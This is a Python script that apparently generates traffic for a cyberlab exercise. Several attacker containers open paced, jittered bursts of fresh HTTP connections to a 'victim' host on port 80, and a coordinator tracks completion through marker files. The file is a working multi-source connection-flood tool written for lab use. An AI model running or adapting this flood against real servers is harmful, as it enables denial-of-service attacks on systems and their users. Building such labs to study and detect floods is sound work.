#!/usr/bin/env python3
"""Multi-source HTTP connection flood for the ddos-multi-source cyberlab lab.

Two roles, chosen by the first argument:

  flood.py source <mode> <victim> <name> <index>
      One attacker container. In "attack" mode, when its index is within ATTACKERS, it opens exactly
      K = round(ATTACK_RATE * ATTACK_SECONDS) short HTTP connections to the victim on port 80 — each a
      fresh SYN from a new source port. JITTER perturbs only the spacing between connections, never K.
      In "benign" mode only attacker-1 sends a few ordinary paced requests; every other source is idle.
      It always writes /coord/<name>.done (try/finally); on any error it also writes /coord/<name>.fail,
      so the coordinator's wait completes in both modes.

  flood.py coordinate <mode> <count>
      The gating generator. It opens NO TCP to the victim (so it never pollutes the SYN count) and waits
      for /coord/attacker-1.done .. /coord/attacker-<count>.done up to ATTACK_SECONDS + 90 s (strictly
      below CYBERLAB_TIMEOUT). It exits non-zero, naming the attacker, if any wrote a .fail marker or a
      done-file is still missing at the timeout.

Only the Python standard library is used. Exit: 0 ok, non-zero on a failed or missing attacker.
"""
import os
import random
import socket
import sys
import time

STARTUP_SECONDS = 2.0
COORD_DIR = "/coord"


def _float(name, default):
    try:
        return float(os.environ.get(name, default))
    except (TypeError, ValueError):
        return float(default)


def _int(name, default):
    try:
        return int(float(os.environ.get(name, default)))
    except (TypeError, ValueError):
        return int(default)


def schedule(rate, seconds, jitter, seed):
    """Exactly K = round(rate * seconds) inter-arrival delays. Jitter spreads each delay around the
    base spacing 1/rate by +/- jitter, so the spacing varies but the connection count K never does.
    Seeded from the source name so sources are not in lockstep yet reproducible."""
    rate = max(float(rate), 0.001)
    k = max(0, round(rate * max(float(seconds), 0.0)))
    base = 1.0 / rate
    rng = random.Random(seed)
    jitter = max(0.0, min(float(jitter), 1.0))
    return [max(0.0, base * (1.0 + rng.uniform(-jitter, jitter))) for _ in range(k)]


def http_get(host, port=80, path="/"):
    """Open one fresh TCP connection (new source port -> new SYN), send a GET, read the reply, close."""
    request = (
        f"GET {path} HTTP/1.1\r\nHost: {host}\r\n"
        "User-Agent: cyberlab-ddos/1.0\r\nConnection: close\r\n\r\n"
    ).encode()
    try:
        with socket.create_connection((host, port), timeout=2.0) as sock:
            sock.settimeout(2.0)
            sock.sendall(request)
            while True:
                if not sock.recv(4096):
                    break
    except OSError:
        return False
    return True


def run_source(mode, victim, name, index):
    attackers = _int("ATTACKERS", 10)
    rate = _float("ATTACK_RATE", 5)
    seconds = _float("ATTACK_SECONDS", 10)
    jitter = _float("JITTER", 0.3)
    done = os.path.join(COORD_DIR, name + ".done")
    fail = os.path.join(COORD_DIR, name + ".fail")
    try:
        time.sleep(STARTUP_SECONDS)
        active = 1 <= index <= attackers
        if mode == "attack" and active:
            delays = schedule(rate, seconds, jitter, name)
            opened = 0
            for delay in delays:
                if http_get(victim):
                    opened += 1
                time.sleep(delay)
            print(f"{name}: attack opened {opened}/{len(delays)} connection(s) to {victim}:80", flush=True)
            if delays and opened < len(delays):
                raise RuntimeError(f"only opened {opened}/{len(delays)} connection(s) to {victim}:80")
        elif mode == "benign" and index == 1:
            sent = 0
            for _ in range(5):
                if http_get(victim):
                    sent += 1
                time.sleep(1.0)
            print(f"{name}: benign sent {sent} ordinary request(s) to {victim}:80", flush=True)
            if sent < 5:
                raise RuntimeError(f"only sent {sent}/5 benign request(s) to {victim}:80")
        else:
            why = "idle (index above ATTACKERS)" if mode == "attack" else "idle (benign non-sender)"
            print(f"{name}: {why}", flush=True)
        return 0
    except Exception as exc:   # noqa: BLE001 - any failure must leave a marker the coordinator sees
        try:
            with open(fail, "w") as f:
                f.write(f"{name}: {exc}\n")
        except OSError:
            pass
        print(f"{name}: FAILED: {exc}", file=sys.stderr, flush=True)
        return 1
    finally:
        try:
            with open(done, "w") as f:
                f.write(name + "\n")
        except OSError:
            pass


def run_coordinate(mode, count):
    time.sleep(STARTUP_SECONDS)
    names = [f"attacker-{i}" for i in range(1, count + 1)]
    deadline = time.time() + min(_float("ATTACK_SECONDS", 10) + 90.0, 280.0)
    while True:
        failed = [n for n in names if os.path.exists(os.path.join(COORD_DIR, n + ".fail"))]
        if failed:
            print(f"generator: attacker(s) reported failure: {', '.join(failed)}", file=sys.stderr, flush=True)
            return 1
        missing = [n for n in names if not os.path.exists(os.path.join(COORD_DIR, n + ".done"))]
        if not missing:
            print(f"generator: all {count} attacker(s) finished ({mode} mode); no TCP sent from the generator", flush=True)
            return 0
        if time.time() >= deadline:
            print(f"generator: timed out waiting for attacker(s): {', '.join(missing)}", file=sys.stderr, flush=True)
            return 1
        time.sleep(0.5)


def main(argv):
    if len(argv) >= 2 and argv[0] == "coordinate":
        try:
            count = int(argv[2]) if len(argv) > 2 else int(float(os.environ.get("ATTACKER_COUNT", "10")))
        except (TypeError, ValueError):
            count = 10
        return run_coordinate(argv[1], count)
    if len(argv) == 5 and argv[0] == "source":
        _role, mode, victim, name = argv[:4]
        try:
            index = int(argv[4])
        except (TypeError, ValueError):
            index = 0
        return run_source(mode, victim, name, index)
    print("usage: flood.py source <mode> <victim> <name> <index> | coordinate <mode> <count>", file=sys.stderr)
    return 2


if __name__ == "__main__":
    sys.exit(main(sys.argv[1:]))
